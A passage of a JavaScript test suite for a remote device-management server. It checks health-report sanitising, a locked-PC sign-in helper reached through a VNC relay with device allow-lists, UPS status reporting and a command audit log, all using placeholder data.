    const healthNow = async () => (await s.req('GET', '/api/devices', { headers: own })).json.devices.find(x => x.id === pc['X-Beam-Device-Id']).status.health;
    const t = Date.now(), iso = ms => new Date(ms).toISOString().replace(/\.\d{3}Z$/, 'Z');
    const hash = 'a'.repeat(64), hash2 = 'b'.repeat(64);
    const health = {
      at: t, checks: [],
      logons: { since: iso(t - 864e5), until: iso(t), first: false,
        ok: [{ user: 'WORK\\robin', type: '10', ip: '100.64.1.9', workstation: 'LAPTOP', via: 'User32', process: 'svchost.exe', n: 3, first: iso(t - 3600e3), last: iso(t - 60e3) }, { user: '', n: 1, first: iso(t), last: iso(t) }],
        failed: [{ user: 'WORK\\admin', type: '3', ip: '10.0.0.7', workstation: '', via: 'NtLmSsp', process: '', status: '0xc000006d', subStatus: 'bad', n: 12, first: iso(t - 600e3), last: iso(t - 5e3) }],
        other: [{ id: 4732, at: iso(t - 100e3), user: 'Builtin\\Administrators', member: 'CN=x', member_sid: 'S-1-5-21-1-2-3-1001', by: 'WORK\\robin' }, { id: 9999, at: iso(t) }],
        more: { ok: 4, failed: 0 } },
      network: { adapters: [{ name: 'Ethernet', description: 'Intel', mac: 'AA-BB-CC-00-11-22', dhcp: false, ipv4: ['192.168.1.20/24', 'nope'], gateway: ['192.168.1.1'], dns: ['1.1.1.1', '<x>'], extra: 1 }],
        proxy: { winhttp: 'proxy:8080', users: [{ user: 'WORK\\robin', enabled: true, server: 'proxy:3128' }] } },
      autostart: { total: 9, added: [{ where: 'HKLM Run', name: 'Updater', run: 'C:\\Users\\Public\\u.exe', flags: ['hidden', 'bogus'], at: t - 1000, args: '--token SECRET' }],
        removed: [{ where: 'Startup', name: 'old.lnk', account: 'WORK\\robin', at: t - 2000 }] },
      accounts: { users: [{ name: 'Administrator', enabled: false, passwordSet: t - 9e9 }, { name: 'robin', enabled: true, lastLogon: t - 1000 }],
        admins: [{ name: 'WORK\\Domain Admins', sid: 'S-1-5-21-1-2-3-512' }, { name: 'x', sid: 'not a sid' }], rdpUsers: [], rdp: { enabled: true, nla: false }, laps: 'maybe' },
      programs: { total: 2, hash, items: [{ name: 'AnyDesk', publisher: 'AnyDesk', version: '9.0', installed: '2026-12-01' }, { name: 'Tool', installed: 'yesterday' }],
        added: [{ name: 'AnyDesk', version: '9.0', at: t - 500 }], removed: [] },
      security: { firewall: { domain: true, private: true, public: 'off' }, smb1: { server: false, client: true }, hosts: { sha256: 'c'.repeat(64), lines: 2 },
        roots: { total: 300, hash, added: [{ thumbprint: 'ab'.repeat(20), subject: 'CN=Odd Root', store: 'Root', at: t - 100 }, { thumbprint: 'zz', store: 'Root', at: t }], removed: [] } },
    };
    assert.equal((await put(health)).status, 204);
    let h = await healthNow();
    assert.deepEqual([h.logons.ok.length, h.logons.ok[0].n, h.logons.failed[0].status, h.logons.failed[0].subStatus, h.logons.other.length, h.logons.other[0].member_sid, h.logons.more],
      [1, 3, '0xc000006d', '', 1, 'S-1-5-21-1-2-3-1001', { ok: 4 }]);
    assert.deepEqual(h.network.adapters[0], { name: 'Ethernet', description: 'Intel', mac: 'aa:bb:cc:00:11:22', dhcp: false, ipv4: ['192.168.1.20/24'], gateway: ['192.168.1.1'], dns: ['1.1.1.1'] });
    assert.deepEqual(h.network.proxy, { winhttp: 'proxy:8080', users: [{ user: 'WORK\\robin', enabled: true, server: 'proxy:3128' }] });
    assert.deepEqual(h.autostart, { total: 9, added: [{ where: 'HKLM Run', name: 'Updater', run: 'C:\\Users\\Public\\u.exe', flags: ['hidden'], at: t - 1000 }],
      removed: [{ name: 'old.lnk', where: 'Startup', account: 'WORK\\robin', at: t - 2000 }] });
    assert.doesNotMatch(JSON.stringify(h), /SECRET/, 'never an argument');
    assert.deepEqual([h.accounts.users.length, h.accounts.admins, h.accounts.rdp, h.accounts.laps], [2, [{ name: 'WORK\\Domain Admins', sid: 'S-1-5-21-1-2-3-512' }, { name: 'x' }], { enabled: true, nla: false }, 'none']);
    assert.deepEqual(h.programs.items, [{ name: 'AnyDesk', publisher: 'AnyDesk', version: '9.0', installed: '2026-12-01' }, { name: 'Tool' }]);
    assert.deepEqual([h.security.firewall, h.security.smb1, h.security.hosts.lines, h.security.roots.added.length, h.security.roots.added[0].thumbprint], [{ domain: true, private: true }, { server: false, client: true }, 2, 1, 'AB'.repeat(20)]);
    // The programs list: kept while the same hash comes without it; a new hash without it has none until it comes.
    assert.equal((await put({ ...health, programs: { total: 2, hash, added: [], removed: [] } })).status, 204);
    assert.equal((await healthNow()).programs.items.length, 2, 'kept: the same list');
    assert.equal((await put({ ...health, programs: { total: 3, hash: hash2, added: [], removed: [] } })).status, 204);
    assert.equal((await healthNow()).programs.items, undefined, 'another list: not the old one');
    // A part that isn't right is left out, never a 400 (a newer agent keeps reporting).
    assert.equal((await put({ ...health, logons: { since: 'yesterday' }, network: 'x', programs: { total: 1, hash: 'short' } })).status, 204);
    h = await healthNow();
    assert.deepEqual([h.logons, h.network, h.programs, h.accounts.laps], [undefined, undefined, undefined, 'none']);
    // In the monitor feed, whole.
    assert.equal((await put(health)).status, 204);
    const key = (await post(s, '/api/work/feeds', { name: 'Site Hub' }, own)).json.key;
    const f = (await s.req('GET', '/api/monitor', { headers: { Authorization: `Bearer ${key}` } })).json.devices.find(x => x.id === pc['X-Beam-Device-Id']).status.health;
    assert.deepEqual([f.logons.failed[0].n, f.network.adapters[0].ipv4, f.autostart.added[0].name, f.accounts.rdp.nla, f.programs.items.length, f.security.roots.total], [12, ['192.168.1.20/24'], 'Updater', false, 2, 300]);
  } finally { await s.stop(); }
});

test('1.57 sign in from afar: the PC’s own app turns its sign-in helper on; the helper’s sign-in does only its own routes from that machine; a locked PC (or one whose app is away) is controlled through it (kind vnc) until it’s signed in; off from another device', async () => {
  const t = await rcSetup('signin157');
  try {
    const { s, laptop, phone, status, rc } = t;
    const pc = { ...t.pc, 'X-Beam-App-Version': '1.45.0' };
    const PC = 'rcdesk00001';
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('signin'));
    const dev = async id => (await s.req('GET', '/api/devices', { headers: laptop })).json.devices.find(d => d.id === id);
    const on = h => s.req('POST', '/api/devices/me/signin', { headers: json(h), body: '{}' });

    // Turning it on: only the PC's own app, Allow remote control on, the app 1.45+.
    let r = await on(pc);
    assert.deepEqual([r.status, r.json.reason], [409, 'not-allowed'], 'remote control off');
    assert.equal((await status(pc, { remoteControl: true, locked: false })).status, 204);
    r = await on(t.pc);
    assert.deepEqual([r.status, r.json.reason], [409, 'old-app']);
    assert.equal((await on(phone)).status, 400, 'not a Windows PC');
    r = await on({ ...pc, ...from(RC_NET.other.ip4) });
    assert.deepEqual([r.status, r.json.reason], [403, 'machine'], 'the PC’s sign-in from another machine');
    r = await on(pc);
    assert.equal(r.status, 201, r.body);
    const token = r.json.token;
    assert.match(token, /^bt_/);
    assert.ok(!s.out.includes(token), 'never in the log');
    assert.deepEqual((await dev(PC)).signIn, { on: true, online: false });

    // The helper's sign-in: its own routes only, from the PC's machine only.
    const helper = { Authorization: `Bearer ${token}`, ...from(RC_NET.pc.ip4) };
    for (const [method, route] of [['GET', '/api/devices'], ['GET', '/api/me'], ['PUT', '/api/devices/me/status'], ['GET', '/api/items'], ['POST', '/api/rc/sessions']]) {
      r = await s.req(method, route, { headers: json(helper), ...(method !== 'GET' && { body: '{}' }) });
      assert.deepEqual([r.status, r.json?.reason], [403, 'signin'], `${method} ${route}`);
    }
    r = await s.req('GET', '/api/signin/update', { headers: { Authorization: `Bearer ${token}`, ...from(RC_NET.other.ip4) } });
    assert.deepEqual([r.status, r.json.reason], [403, 'machine']);
    assert.equal((await s.req('PUT', '/api/signin/status', { headers: json(helper), body: JSON.stringify({ version: '1.0.0', desktop: 'default' }) })).status, 409, 'its stream first');
    const hEv = await openEvents(s.port, helper, '/api/signin/events');
    assert.equal((await hEv.wait('hello')).data.device, PC);
    const put = body => s.req('PUT', '/api/signin/status', { headers: json(helper), body: JSON.stringify(body) });
    assert.equal((await put({ version: '1.0', desktop: 'default' })).status, 400);
    assert.equal((await put({ version: '1.0.0', desktop: 'lockscreen' })).status, 400);
    assert.equal((await put({ version: '1.0.0', desktop: 'default', user: 'Robin' })).status, 200);
    let d = await dev(PC);
    assert.deepEqual([d.signIn, d.can.signIn], [{ on: true, online: true, version: '1.0.0', desktop: 'default' }, false]);

    // Signed in and unlocked: Control as usual; kind vnc says so.
    const start = (h, kind) => rc('POST', 'sessions', h, { device: PC, ...(kind && { kind }) });
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    const lapEv = await openEvents(s.port, laptop, '/api/events?mode=background');
    for (const e of [pcEv, lapEv]) await e.wait('hello');
    r = await start(laptop, 'vnc');
    assert.deepEqual([r.status, r.json.reason], [409, 'unlocked']);
    // (1.59.1) A helper before 1.0.2 said winlogon whenever anyone was signed in: with the PC's app there and unlocked,
    // Control stays the app's; a 1.0.2 helper is taken at its word.
    await put({ version: '1.0.1', desktop: 'winlogon', user: 'Robin' });
    d = await dev(PC);
    assert.deepEqual([d.can.remoteControl, d.can.signIn], [true, false], 'an old helper’s winlogon, the app unlocked');
    assert.deepEqual([(await start(laptop, 'vnc')).json.reason], ['unlocked']);
    await put({ version: '1.0.2', desktop: 'winlogon', user: 'Robin' });
    assert.equal((await dev(PC)).can.signIn, true, 'a 1.0.2 helper’s winlogon');
    await put({ version: '1.0.0', desktop: 'default', user: 'Robin' });

    // Locked: Control moves over to the helper (kind vnc); the keyboard-and-mouse share doesn't.
    await status(pc, { locked: true });
    await put({ version: '1.0.0', desktop: 'winlogon', user: 'Robin' });
    d = await dev(PC);
    assert.deepEqual([d.can.remoteControl, d.can.signIn], [false, true]);
    r = await start(laptop);
    assert.deepEqual([r.status, r.json.reason], [409, 'vnc'], 'the viewer hears to move over');
    assert.deepEqual([(await start(laptop, 'kvm')).json.reason], ['locked']);
    r = await start(laptop, 'vnc');
    assert.equal(r.status, 201, r.body);
    const id = r.json.id;
    const req1 = (await hEv.wait('rc-request', x => x.id === id, 2000)).data;
    assert.deepEqual([req1.kind, req1.signin, req1.from, req1.viewer.node, req1.viewer.stableId], ['vnc', true, 'rclaptop001', 'robin-laptop', 'nLAPTOP']);
    await sleep(200);
    assert.ok(!pcEv.events.some(e => e.event === 'rc-request'), 'not to the PC’s locked app');
    const route = `/api/rc/sessions/${id}/vnc`;
    assert.equal((await wsOpen(s.port, route, pc)).status, 404, 'the PC’s app isn’t this session’s PC side');
    assert.equal((await wsOpen(s.port, route, { Authorization: `Bearer ${token}`, ...from(RC_NET.other.ip4) })).status, 404, 'the helper’s sign-in from elsewhere');
    const viewer = await wsOpen(s.port, route, { ...laptop, 'Sec-WebSocket-Protocol': 'binary' });
    assert.equal(viewer.status, 101);
    assert.equal((await s.req('POST', `/api/rc/sessions/${id}/lease`, { headers: json(helper), body: '{}' })).status, 200);
    const host = await wsOpen(s.port, route, helper);
    assert.equal(host.status, 101);
    host.send('RFB 003.008\n');
    await waitFor(() => viewer.data.toString() === 'RFB 003.008\n', 3000);
    viewer.send('RFB 003.008\n');
    await waitFor(() => host.data.toString() === 'RFB 003.008\n', 3000);
    assert.equal((await rc('GET', 'sessions', laptop)).json.sessions.find(x => x.id === id).state, 'live');
    // Signed in: the helper ends it (signed-in), the viewer hears why and both sides close.
    assert.equal((await s.req('POST', `/api/rc/sessions/${id}/end`, { headers: json(helper), body: JSON.stringify({ reason: 'signed-in' }) })).status, 204);
    assert.equal((await lapEv.wait('rc-end', x => x.id === id, 2000)).data.reason, 'signed-in');
    await waitFor(() => viewer.ended && host.ended, 3000);
    assert.equal((await s.req('POST', `/api/rc/sessions/${id}/lease`, { headers: json(helper), body: '{}' })).status, 410);

    // After a restart: the PC's app is away (its last word was unlocked), the helper at the sign-in screen.
    pcEv.close();
    await status(pc, { locked: false });
    await waitFor(async () => (await dev(PC)).online === false, 3000);
    await put({ version: '1.0.0', desktop: 'winlogon' });
    assert.equal((await dev(PC)).can.signIn, true);
    r = await start(laptop, 'vnc');
    assert.equal(r.status, 201, r.body);
    const id2 = r.json.id;
    await hEv.wait('rc-request', x => x.id === id2, 2000);
    // The helper gone: its sessions end, and the PC can't be signed in to.
    hEv.close();
    assert.equal((await lapEv.wait('rc-end', x => x.id === id2, 3000)).data.reason, 'stopped');
    await waitFor(async () => (await dev(PC)).signIn?.online === false, 3000);
    r = await start(laptop, 'vnc');
    assert.equal(r.status, 400, 'no helper: kind vnc isn’t for a Windows PC');

    // Off from another device: the helper's sign-in is revoked, its stream ends.
    const hEv2 = await openEvents(s.port, helper, '/api/signin/events');
    await hEv2.wait('hello');
    assert.equal((await s.req('DELETE', `/api/devices/${PC}/signin`, { headers: laptop })).status, 204);
    await waitFor(() => hEv2.closed, 3000);
    assert.equal((await s.req('GET', '/api/signin/update', { headers: helper })).status, 401);
    assert.equal((await dev(PC)).signIn, undefined);
    // On again: a new sign-in; only one at a time.
    await status(pc, { locked: false });
    const token2 = (await on(pc)).json.token;
    const token3 = (await on(pc)).json.token;
    assert.equal((await s.req('GET', '/api/signin/update', { headers: { Authorization: `Bearer ${token2}`, ...from(RC_NET.pc.ip4) } })).status, 401, 'the older one revoked');
    assert.equal((await s.req('GET', '/api/signin/update', { headers: { Authorization: `Bearer ${token3}`, ...from(RC_NET.pc.ip4) } })).status, 200);

    assert.match(s.out, /Desktop turned on signing in from afar \(its sign-in helper\)/);
    assert.match(s.out, /Desktop's sign-in helper connected/);
    assert.match(s.out, /Robin Laptop asked to control Desktop \(its sign-in screen, through its sign-in helper\)/);
    assert.match(s.out, /Robin Laptop stopped controlling Desktop after \d+ s \(signed-in, by Desktop\)/);
    assert.match(s.out, /Robin Laptop turned off signing in from afar on Desktop/);
    assert.match(s.out, /Refused Desktop's sign-in helper from another machine/);
    for (const e of [lapEv]) e.close();
  } finally { await t.stop(); }
});

test('1.57 the sign-in helper (BeamSignIn.exe, console + test mode): installs with the PC’s helper sign-in and its list of devices, shows the sign-in screen through the VNC relay (a Tight JPEG), steps aside once the PC is signed in, refuses a device not on the list, takes a new list over its pipe', async () => {
  const exe = path.join(ROOT, 'signin', 'bin', 'BeamSignIn.exe');
  if (!IS_WIN || !fs.existsSync(exe)) return console.log('    (skipped: BeamSignIn.exe isn’t built: signin\\build.cmd)');
  const LAP = '100.64.94.20', PHONE = '100.64.94.30';
  const ts = await fakeTailscale({
    self: ['100.64.94.100'],
    peers: [{ name: 'robin-laptop', ips: [LAP], user: 'robin@example.com' }, { name: 'pixel', ips: [PHONE], user: 'robin@example.com' }],
    whois: { [LAP]: { login: 'robin@example.com', node: 'robin-laptop', stableId: 'nLAP', ips: [LAP] }, [PHONE]: { login: 'robin@example.com', node: 'pixel', stableId: 'nPIX', ips: [PHONE] } },
  });
  // (the PC is this server's own: its account is the fake tailnet's own, owner@example.com)
  const s = await startServer('signin-helper', 8792, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket, BEAM_TAILSCALE_OWNERS: 'robin@example.com,owner@example.com' } });
  const data = path.join(TMP, 'signin-helper-data');
  const desk = path.join(TMP, 'signin-desktop.txt');
  const pipe = `BeamSignInTest-${process.pid}`;
  const env = { ...process.env, BEAMWORK_DATA: data, BEAMWORK_TEST: '1', BEAMSIGNIN_TEST_DESKTOP: desk, BEAMSIGNIN_TEST_PIPE: pipe };
  let helper = null;
  try {
    // The PC's own app (this server's PC: its requests come from here), the laptop and the phone (by Tailscale).
    const pc = app(s.key, 'ownpc000157', 'Office PC', 'windows', { 'X-Beam-Profile': 'a1a1a1a1a1a1a1a1', 'X-Beam-App-Version': '1.45.0' });
    const own = app(s.key, 'ownlaptop57', 'Robin Laptop', 'windows', { ...from(LAP), 'X-Beam-Profile': 'b2b2b2b2b2b2b2b2', 'X-Beam-App-Version': '1.45.0' });
    const phone = app(s.key, 'ownphone157', 'Pixel', 'android', { ...from(PHONE), 'X-Beam-Profile': 'c3c3c3c3c3c3c3c3', 'X-Beam-App-Version': '1.29.0' });
    for (const h of [pc, own, phone]) await s.req('GET', '/api/me', { headers: h });
    assert.equal((await s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify({ remoteControl: true, locked: true }) })).status, 204);
    const made = await post(s, '/api/devices/me/signin', {}, pc);
    assert.equal(made.status, 201, `${made.body} ${s.out.split('\n').filter(l => /remote control|Office PC/.test(l)).join(' | ')}`);
    const token = made.json.token;
    const tokenFile = path.join(TMP, 'signin-token.txt'), allowedFile = path.join(TMP, 'signin-allowed.json');
    fs.writeFileSync(tokenFile, token);
    fs.writeFileSync(allowedFile, JSON.stringify({ allowed: [{ id: 'ownlaptop57', node: 'nLAP', name: 'Robin Laptop' }] })); // (pinned to the machine's StableID, as the PC's app keeps them)
    fs.writeFileSync(desk, 'winlogon');
    const install = spawnSync(exe, ['install', '--server', `http://127.0.0.1:${s.port}`, '--device', 'ownpc000157', '--token-file', tokenFile, '--allowed-file', allowedFile], { env, encoding: 'utf8' });
    assert.equal(install.status, 0, install.stdout + install.stderr);
    const cfg = fs.readFileSync(path.join(data, 'config.json'), 'utf8');
    assert.ok(!cfg.includes(token) && JSON.parse(cfg).token, 'the sign-in kept sealed');
    assert.ok(!fs.existsSync(tokenFile) && !fs.existsSync(allowedFile), 'the hand-over files are gone');
    helper = spawn(exe, ['console'], { env, stdio: ['ignore', 'pipe', 'pipe'] });
    let out = '';
    helper.stdout.on('data', d => { out += d; });
    helper.stderr.on('data', d => { out += d; });
    const dev = async id => (await s.req('GET', '/api/devices', { headers: own })).json.devices.find(d => d.id === id);
    await waitFor(async () => (await dev('ownpc000157')).signIn?.desktop === 'winlogon', 20000).catch(() => { throw new Error(`the helper didn't report: ${out}`); });
    const d = await dev('ownpc000157');
    const builtVersion = /Version \{ public const string Text = "([^"]+)"/.exec(fs.readFileSync(path.join(ROOT, 'signin', 'src', 'SignIn.cs'), 'utf8'))[1];
    assert.deepEqual([d.signIn.online, d.signIn.version, d.can.signIn], [true, builtVersion, true]);

    // The sign-in screen through the relay: RFB 3.8, then a Tight JPEG of the screen (test mode plays no input).
    const lapEv = await openEvents(s.port, own, '/api/events?mode=background');
    await lapEv.wait('hello');
    let r = await post(s, '/api/rc/sessions', { device: 'ownpc000157', kind: 'vnc' }, own);
    assert.equal(r.status, 201, r.body);
    const id = r.json.id;
    const v = await wsOpen(s.port, `/api/rc/sessions/${id}/vnc`, own);
    assert.equal(v.status, 101);
    let at = 0;
    const take = async n => { await waitFor(() => v.data.length >= at + n, 20000).catch(() => { throw new Error(`no RFB data: ${out}`); }); const b = v.data.subarray(at, at + n); at += n; return b; };
    assert.equal((await take(12)).toString(), 'RFB 003.008\n');
    v.send(Buffer.from('RFB 003.008\n'));
    assert.deepEqual([...(await take(2))], [1, 1]);
    v.send(Buffer.from([1]));
    assert.equal((await take(4)).readUInt32BE(0), 0);
    v.send(Buffer.from([1]));
    const init = await take(24);
    const w = init.readUInt16BE(0), h = init.readUInt16BE(2);
    await take(init.readUInt32BE(20));
    const enc = Buffer.alloc(8);
    enc[0] = 2;
    enc.writeUInt16BE(1, 2);
    enc.writeInt32BE(7, 4);
    v.send(enc);
    const ask = Buffer.alloc(10);
    ask[0] = 3;
    ask.writeUInt16BE(w, 6);
    ask.writeUInt16BE(h, 8);
    v.send(ask);
    assert.equal((await take(4))[0], 0, 'FramebufferUpdate');
    const rect = await take(12);
    assert.equal(rect.readInt32BE(8), 7, 'Tight');
    assert.equal((await take(1))[0], 0x90, 'JPEG');
    assert.equal((await dev('ownpc000157')).can.signIn, true);
    // Signed in at the PC: the helper ends it (signed-in) within a few seconds; the viewer hears why.
    fs.writeFileSync(desk, 'default');
    assert.equal((await lapEv.wait('rc-end', x => x.id === id, 8000)).data.reason, 'signed-in');
    await waitFor(() => v.ended, 3000);
    await waitFor(async () => (await dev('ownpc000157')).signIn.desktop === 'default', 5000);
    r = await post(s, '/api/rc/sessions', { device: 'ownpc000157', kind: 'vnc' }, own);
    assert.equal(r.json.reason, 'unlocked', 'signed in and unlocked: Control as usual');

    // Locked again; the phone isn't on the PC's list: refused (not-listed).
    fs.writeFileSync(desk, 'winlogon');
    await waitFor(async () => (await dev('ownpc000157')).signIn.desktop === 'winlogon', 5000);
    const phoneEv = await openEvents(s.port, phone, '/api/events?mode=background');
    await phoneEv.wait('hello');
    r = await post(s, '/api/rc/sessions', { device: 'ownpc000157', kind: 'vnc' }, phone);
    assert.equal(r.status, 201, r.body);
    assert.equal((await phoneEv.wait('rc-end', x => x.id === r.json.id, 8000)).data.reason, 'not-listed');
    // Its Beam app gives a new list over the pipe (one JSON line; "ok"): now the phone may.
    const answer = await new Promise((resolve, reject) => {
      const c = require('node:net').connect(`\\\\.\\pipe\\${pipe}`, () => c.write(`${JSON.stringify({ allowed: [{ id: 'ownlaptop57', node: 'nLAP' }, { id: 'ownphone157', node: 'nPIX', name: 'Pixel' }] })}\n`));
      let got = '';
      c.on('data', b => { got += b; if (got.includes('\n')) { c.end(); resolve(got.trim()); } });
      c.on('error', reject);
      setTimeout(() => reject(new Error('no answer on the pipe')), 5000);
    });
    assert.equal(answer, 'ok');
    r = await post(s, '/api/rc/sessions', { device: 'ownpc000157', kind: 'vnc' }, phone);
    assert.equal(r.status, 201, r.body);
    const v2 = await wsOpen(s.port, `/api/rc/sessions/${r.json.id}/vnc`, phone);
    await waitFor(() => v2.data.length >= 12, 20000).catch(() => { throw new Error(`no RFB data for the phone: ${out}`); });
    assert.equal(v2.data.subarray(0, 12).toString(), 'RFB 003.008\n');
    v2.close();
    for (const e of [lapEv, phoneEv]) e.close();

    const log = fs.readFileSync(path.join(data, 'logs', 'signin.log'), 'utf8');
    assert.match(log, /The PC's screen: winlogon/);
    assert.match(log, /Signed in: the session ends, the PC's Beam app takes over/);
    assert.match(log, /Refused Pixel's request to sign in to this PC: that device isn't on this PC's list/);
    assert.match(log, /The devices that may sign in from afar: Robin Laptop/);
    assert.ok(!log.includes(token), 'never its sign-in');
    assert.match(s.out, /Office PC's sign-in helper connected/);
    helper.kill();
    helper = null;
    const remove = spawnSync(exe, ['uninstall'], { env, encoding: 'utf8' });
    assert.equal(remove.status, 0, remove.stdout + remove.stderr);
    assert.ok(!fs.existsSync(data), 'its settings are gone');
  } finally {
    if (helper) helper.kill();
    await s.stop();
    await ts.close();
  }
});

test('1.58 the UPS HW Blackbox reads on a PC (Windows 1.46): in its status, checked, on its page and in the monitor feed (serial number never), a switch to battery in the log; bad values refused', async () => {
  const IP = { laptop: '100.64.58.20', desk: '100.64.58.21', hub: '100.64.58.30' };
  const ts = await fakeTailscale({
    self: ['100.64.58.100'],
    peers: [
      { name: 'robin-laptop', ips: [IP.laptop], user: 'robin@example.com' },
      { name: 'shop-desktop', ips: [IP.desk], user: 'robin@example.com' },
      { name: 'hub-server', ips: [IP.hub], user: 'robin@example.com' },
    ],
  });
  const s = await startServer('hwbups158', 8795, { env: { BEAM_TAILSCALE: '', BEAM_TAILSCALE_SOCKET: ts.socket, BEAM_TAILSCALE_OWNERS: 'robin@example.com' } });
  try {
    const K = s.key;
    const own = app(K, 'ownlaptop58', 'Robin Laptop', 'windows', from(IP.laptop));
    const pc = app(K, 'shopdesk158', 'Shop Desktop', 'windows', { 'X-Beam-App-Version': '1.46.0', ...from(IP.desk) });
    for (const h of [own, pc]) assert.equal((await s.req('GET', '/api/me', { headers: h })).status, 200);
    assert.ok((await s.req('GET', '/api/info', { headers: pc })).json.features.includes('hw-blackbox-ups'), 'the feature');
    const put = body => s.req('PUT', '/api/devices/me/status', { headers: json(pc), body: JSON.stringify(body) });
    const t = Date.now();
    const ups = {
      state: 'on wall power', model: 'CPS CP1500PFCLCDa', serial: 'CXXKV2000123', inputV: 121, outputV: 121, batteryV: 25.5, loadPct: 18, loadW: 182,
      chargePct: 100, runtimeMin: 48.33, ratedVA: 1500, ratedW: 1000, nominalV: 120, transferLowV: 103, transferHighV: 135, batteryNominalV: 24,
      readAt: t - 5000, test: 'none run', flags: ['fully charged'], lastEvent: { at: t - 3600e3, text: 'connected' },
      runtime: { pct: 99, nowMin: 46.4, bestMin: 46.6, bestDay: '2026-12-01', days: 11, bandW: [175, 200] },
      wall: { medianV: 120, usualV: [118, 122], lowestV: 114, lowestAt: t - 7200e3, highestV: 123, highestAt: t - 9000e3, dips: 3, rises: 0, outside: 0, rangeV: [110, 127] },
      later: 'left out',
    };
    let r = await put({ hwBlackbox: { version: '1.6.0', counts: { ok: 17 }, ups } });
    assert.equal(r.status, 204, r.body);
    const { serial, later, ...kept } = ups;
    const want = { ...kept, runtimeMin: 48.3 };
    const statusOf = async () => (await s.req('GET', '/api/devices', { headers: own })).json.devices.find(d => d.id === 'shopdesk158').status;
    assert.deepEqual((await statusOf()).hwBlackbox.ups, want, 'on its page: checked, rounded, its serial number and unknown keys left out');
    // the monitor feed has it all (feedStatus passes HW Blackbox's summary as checked)
    r = await post(s, '/api/work/feeds', { name: 'Site Hub' }, own);
    assert.equal(r.status, 201, r.body);
    const feed = await s.req('GET', '/api/monitor', { headers: { ...from(IP.hub), Authorization: `Bearer ${r.json.key}` } });
    assert.equal(feed.status, 200, feed.body);
    assert.deepEqual(feed.json.devices.find(d => d.id === 'shopdesk158').status.hwBlackbox.ups, want, 'in the monitor feed');
    assert.doesNotMatch(feed.body, /CXXKV2000123/, 'never its serial number');
    // a switch to battery: in the log, with what's left
    r = await put({ hwBlackbox: { version: '1.6.0', ups: { state: 'on battery', since: t - 20e3, inputV: 0, chargePct: 87, runtimeMin: 31.6, flags: ['charging'] } } });
    assert.equal(r.status, 204, r.body);
    await waitFor(() => /Shop Desktop's UPS: on battery \(was on wall power\), battery 87 %, about 32 min left/.test(s.out), 5000);
    r = await put({ hwBlackbox: { version: '1.6.0', ups: { state: 'on wall power', inputV: 120 } } });
    await waitFor(() => /Shop Desktop's UPS: on wall power \(was on battery\)$/m.test(s.out), 5000);
    r = await put({ hwBlackbox: { version: '1.6.0', ups: { state: 'on wall power', inputV: 119 } } });
    assert.equal((s.out.match(/Shop Desktop's UPS:/g) || []).length, 2, 'only switches are logged');
    // gone from the summary (no UPS this run): gone from the page
    assert.equal((await put({ hwBlackbox: { version: '1.6.0' } })).status, 204);
    assert.equal((await statusOf()).hwBlackbox.ups, undefined);
    // bad values: the report is refused
    const u = o => ({ hwBlackbox: { version: '1.6.0', ups: { state: 'on wall power', ...o } } });
    for (const bad of [
      { hwBlackbox: { version: '1.6.0', ups: 'yes' } }, u({ state: 'resting' }), u({ inputV: -1 }), u({ inputV: 500 }), u({ chargePct: 101 }), u({ loadPct: '18' }),
      u({ readAt: t + 5 * 86400e3 }), u({ model: 'm'.repeat(81) }), u({ flags: 'overload' }), u({ flags: Array(13).fill('x') }), u({ test: 't'.repeat(41) }),
      u({ lastEvent: { at: t, text: '' } }), u({ wallSpell: { kind: 'odd', since: t } }), u({ runtime: { pct: 99, nowMin: 1, bestMin: 1, bestDay: 'Dec 1', days: 1 } }),
      u({ wall: { medianV: 120, usualV: [118], lowestV: 114, highestV: 123, dips: 0, rises: 0, outside: 0 } }), u({ wall: { medianV: 120, usualV: [118, 122], lowestV: 114, highestV: 123, dips: -1, rises: 0, outside: 0 } }),
    ]) {
      assert.equal((await put(bad)).status, 400, JSON.stringify(bad).slice(0, 140));
    }
  } finally {
    await s.stop();
    await ts.close();
  }
});

test('1.59 the audit record: a command with its text and output (its end joined, the output’s SHA-256), remote control, a PC’s own switches, files, power; filters; only a trusted sign-in made to last reads it; the chain checks and finds a changed line; in exports; the hub’s feed gets who/what/when for work PCs only, never the text', async () => {
  const t = await rcSetup('audit');
  try {
    const { s, laptop, status } = t;
    const pc = { ...t.pc, 'X-Beam-App-Version': '1.40.0' };
    const aud = (q = '', h = laptop) => s.req('GET', `/api/audit${q}`, { headers: h });
    assert.ok((await s.req('GET', '/api/info', { headers: laptop })).json.features.includes('audit'));
    // A PC's first report sets its switches: not recorded. Later ones that change them are, as the PC's own.
    await status(pc, { remoteControl: true, locked: false, commands: true });
    let r = await aud();
    assert.equal(r.status, 200, r.body);
    assert.equal(r.headers['cache-control'], 'no-store');
    assert.deepEqual([r.json.entries.length, r.json.more, r.json.seq], [0, false, 0]);
    assert.ok(r.json.kinds.includes('command') && r.json.kinds.includes('files'));
    await status(pc, { commands: false });
    await status(pc, { commands: true });
    r = await aud('?kind=switch');
    assert.deepEqual(r.json.entries.map(e => [e.act, e.by.id, e.pc.id, e.d.switch]), [['on', 'rcdesk00001', 'rcdesk00001', 'commands'], ['off', 'rcdesk00001', 'rcdesk00001', 'commands']]);
    assert.match(r.json.entries[1].what, /turned off commands \(at the PC\)/);
    // A command: the text as sent, what it printed as it came, the end.
    const pcEv = await openEvents(s.port, pc, '/api/events?mode=background');
    await pcEv.wait('hello');
    const secret = 'Set-Secret -Value "hunter2-not-real"';
    const run = await openCommand(s.port, laptop, '/api/devices/rcdesk00001/commands', { shell: 'powershell', command: `Get-Date\r\n${secret}` });
    const id = (await run.wait('start')).data.id;
    await pcEv.wait('command-run', d => d.id === id, 1500);
    const out = body => s.req('POST', '/api/devices/me/commands', { headers: json(pc), body: JSON.stringify(body) });
    await out({ id, seq: 1, running: true });
    await out({ id, seq: 2, out: [{ s: 'o', t: 'Thursday, 17 December\r\n' }, { s: 'e', t: 'Set-Secret: not recognized ü\r\n' }] });
    await out({ id, seq: 3, end: { code: 1, ms: 950 } });
    await waitFor(() => run.ended, 2000);
    const printed = 'Thursday, 17 December\r\nSet-Secret: not recognized ü\r\n';
    let cmd;
    await waitFor(async () => { cmd = (await aud('?kind=command')).json.entries; return cmd.length === 1 && cmd[0].end; }, 3000);
    const [c] = cmd;
